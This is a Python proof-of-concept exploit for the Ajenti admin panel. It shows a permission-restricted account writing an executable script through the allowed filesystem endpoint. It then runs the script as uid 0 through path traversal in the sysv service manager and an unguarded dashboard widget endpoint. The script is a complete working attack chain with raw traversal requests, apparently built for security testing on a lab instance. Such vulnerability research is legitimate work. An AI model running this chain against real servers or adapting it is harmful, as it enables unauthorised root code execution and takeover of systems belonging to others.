#!/usr/bin/env python3
"""Permission-bypass probe: sysv ServiceManager path traversal executes an
arbitrary executable from an authenticated, permission-restricted users-provider
account.

The test account is mapped to uid 0 (the default uid proposed by the auth_users
UI for new accounts) but has every panel permission revoked except
filesystem:read/write. Terminal and services:manage are denied. The probe:
  1. shows terminal/script, terminal/create, services/do and core/config are 403;
  2. writes an executable script through the allowed filesystem:write endpoint;
  3. triggers the sysv get_service path traversal through
     GET /api/services/manager/sysv/<id> and via the dashboard widget endpoint;
  4. reads the marker produced by the script (uid=0).
The original config/users state is restored at the end.
"""
import base64
import http.client
import json
import os
import sys
import time

import requests

BASE = os.environ.get('AJENTI_BASE', 'http://127.0.0.1:24142')
ROOT_USER = os.environ.get('AJENTI_ROOT_USER', 'root')
ROOT_PASS = os.environ.get('AJENTI_ROOT_PASS', 'AjentiRootPass!2026')
TEST_USER = os.environ.get('AJENTI_TEST_USER', 'ajentirestricted')
TEST_UID = int(os.environ.get('AJENTI_TEST_UID', '0'))
TEST_PASS = 'AjentiRestrictedPass!2026'
HOST = '127.0.0.1'
PORT = 24142

def sess():
    s = requests.Session()
    s.trust_env = False
    return s

def show(label, r):
    print(f'--- {label}: HTTP {r.status_code}')
    print('headers:', {k: v for k, v in r.headers.items() if k.lower() in
                        ('set-cookie', 'x-auth-identity', 'content-type', 'x-worker-name', 'location')})
    print('body:', r.text[:1500])
    return r

def enc_path(p):
    return p.replace('/', '%2F')

def main():
    root = sess()
    r = root.post(BASE + '/api/core/auth', json={'mode': 'normal', 'username': ROOT_USER, 'password': ROOT_PASS})
    show('root login', r)
    if r.json().get('success') is not True:
        return 2
    cfg = root.get(BASE + '/api/core/config').json()
    original_users = root.get(BASE + '/api/auth-users/config').json()
    permissions = root.get(BASE + '/api/core/permissions').json()
    print('permission ids:', len(permissions), [p['id'] for p in permissions][:20], '...')
    perm_map = {p['id']: False for p in permissions}
    perm_map['filesystem:read'] = True
    perm_map['filesystem:write'] = True
    print('effective test permissions true:', [k for k, v in perm_map.items() if v])
    print('denied interesting perms:',
          {k: perm_map.get(k) for k in ['terminal:open', 'terminal:scripts', 'services:manage',
                                        'core:config:read', 'core:config:write', 'plugins:install',
                                        'packages:install', 'crontab:write']})

    try:
        users_payload = {'users': {TEST_USER: {'email': 'restricted@lab.local', 'uid': TEST_UID,
                                               'permissions': perm_map}}}
        show('create restricted users account', root.post(BASE + '/api/auth-users/config', json=users_payload))
        show('set account password', root.post(BASE + '/api/auth-users/password/' + TEST_USER,
                                               data=TEST_PASS.encode()))
        new_auth = dict(cfg['auth'])
        new_auth['provider'] = 'users'
        show('switch provider to users', root.post(BASE + '/api/core/config', json={'auth': new_auth}))
        time.sleep(1)

        user = sess()
        show('restricted user login', user.post(BASE + '/api/core/auth',
              json={'mode': 'normal', 'username': TEST_USER, 'password': TEST_PASS}))
        show('restricted identity', user.get(BASE + '/api/core/identity'))

        # Permission checks that must deny this account.
        show('denied terminal/script', user.post(BASE + '/api/terminal/script', json={'script': 'id'}))
        show('denied terminal/create', user.post(BASE + '/api/terminal/create', json={'command': 'id'}))
        show('denied services/do', user.post(BASE + '/api/services/do/start/sysv/cron'))
        show('denied core/config write', user.post(BASE + '/api/core/config',
              json={'auth': {'allow_sudo': True, 'emails': {}, 'provider': 'users',
                             'users_file': '/etc/ajenti/users.yml'}}))

        payload = '#!/bin/sh\nid > /tmp/aj_sysv_probe_out\nhostname >> /tmp/aj_sysv_probe_out\necho SYSV_SERVICE_PERM_BYPASS >> /tmp/aj_sysv_probe_out\nexit 0\n'
        for label, enc in [('encoded', True), ('double-slash', False)]:
            if enc:
                url = BASE + '/api/filesystem/write/' + enc_path('/tmp/aj_sysv_probe') + '?encoding=utf-8'
            else:
                url = BASE + '/api/filesystem/write//tmp/aj_sysv_probe?encoding=utf-8'
            r = user.post(url, data=payload.encode())
            show('filesystem write using ' + label, r)
            if r.status_code == 200:
                break
        for label, enc in [('encoded', True), ('double-slash', False)]:
            if enc:
                url = BASE + '/api/filesystem/chmod/' + enc_path('/tmp/aj_sysv_probe')
            else:
                url = BASE + '/api/filesystem/chmod//tmp/aj_sysv_probe'
            r = user.post(url, json={'mode': 0o755})
            show('filesystem chmod using ' + label, r)
            if r.status_code == 200:
                break

        # Raw HTTP path to bypass client-side dot-segment normalisation.
        cookie = user.cookies.get('session')
        raw_path = '/api/services/manager/sysv/%2e%2e%2f%2e%2e%2ftmp%2faj_sysv_probe'
        print('--- raw GET', raw_path)
        conn = http.client.HTTPConnection(HOST, PORT, timeout=20)
        conn.request('GET', raw_path, headers={'Cookie': 'session=' + cookie})
        resp = conn.getresponse()
        body = resp.read().decode('utf-8', 'replace')
        print('raw GET HTTP', resp.status, dict(resp.getheaders()))
        print('raw GET body:', body[:1500])
        conn.close()

        # Same manager reachable through the dashboard widget endpoint, which
        # has no permission decorator at all.
        show('dashboard widget service get_service', user.post(BASE + '/api/dashboard/widgets-values', json=[
            {'id': '1', 'typeId': 'service',
             'config': {'manager_id': 'sysv', 'service_id': '../../tmp/aj_sysv_probe'}}
        ]))

        # Read the marker through the attacker's own allowed filesystem:read.
        r = user.get(BASE + '/api/filesystem/read/' + enc_path('/tmp/aj_sysv_probe_out'))
        show('read marker via restricted filesystem:read', r)
        print('MARKER:', r.text)
    except Exception as e:
        print('EXCEPTION:', repr(e))
        return 4
    finally:
        try:
            show('restore users.yml', root.post(BASE + '/api/auth-users/config', json=original_users))
        except Exception as e:
            print('restore users error', repr(e))
        try:
            show('restore provider', root.post(BASE + '/api/core/config', json={'auth': cfg['auth']}))
        except Exception as e:
            print('restore provider error', repr(e))
    return 0

if __name__ == '__main__':
    sys.exit(main())

